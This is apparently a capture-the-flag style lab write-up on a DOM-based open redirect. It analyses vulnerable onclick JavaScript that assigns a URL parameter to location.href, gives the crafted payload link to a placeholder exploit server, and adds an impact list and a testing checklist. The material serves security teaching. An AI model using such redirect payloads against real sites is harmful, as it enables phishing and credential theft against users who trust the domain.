## Lab

- Vulnerability: `DOM-based Open Redirection`
    
- Goal: Redirect the victim to the exploit server.
    

## Source

The vulnerable JavaScript code was found in the post page:

```javascript
<a href='#' onclick='
returnUrl = /url=(https?:\/\/.+)/.exec(location);
location.href = returnUrl ? returnUrl[1] : "/"
'>
```

## Vulnerability Analysis

- The script reads the current URL using `location`.
    
- It searches for the parameter:
    

```text
url=
```

- The regular expression accepts URLs beginning with:
    

```text
https://
```

or

```text
http://
```

- The extracted URL is then assigned directly to:
    

```javascript
location.href = returnUrl[1]
```

- There is no validation that the destination belongs to the original website.
    

Therefore, the `url` parameter can be controlled by the attacker.

## Exploitation

I added a malicious `url` parameter to the post URL:

```text
/post?postId=1&url=https://exploit-server.net/exploit
```

Full payload used in the lab:

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=1&url=https://exploit-YOUR-LAB-ID.exploit-server.net/exploit
```

When the vulnerable JavaScript executes:

```javascript
returnUrl = /url=(https?:\/\/.+)/.exec(location);
```

it extracts:

```text
https://exploit-YOUR-LAB-ID.exploit-server.net/exploit
```

Then:

```javascript
location.href = returnUrl[1]
```

redirects the browser to the exploit server.

## Why It Works

```text
User-controlled URL
        ↓
url=https://exploit-server.net/exploit
        ↓
Regex extracts the URL
        ↓
location.href = extracted URL
        ↓
Browser redirects
```

## Impact

An attacker can create a malicious link containing a trusted application's domain and redirect users to an attacker-controlled website.

Possible impact:

- Phishing
    
- Social engineering
    
- Credential theft
    
- Abuse of trusted-domain reputation
    

## Key Takeaway

When analyzing DOM-based open redirects, look for JavaScript that:

```javascript
location.href = userControlledValue
```

or:

```javascript
window.location = userControlledValue
```

and trace where the value comes from, especially:

```javascript
location
location.href
location.search
location.hash
document.URL
```

If the destination is not properly validated, an open redirect may be possible.

## Burp / Testing Checklist

-  Identify JavaScript that modifies `location.href`.
    
-  Trace the value assigned to the redirect.
    
-  Check whether URL parameters influence that value.
    
-  Test with an external HTTPS URL.
    
-  Confirm that the browser actually leaves the target domain.
    
-  Check whether the redirect can be triggered through a victim-facing link.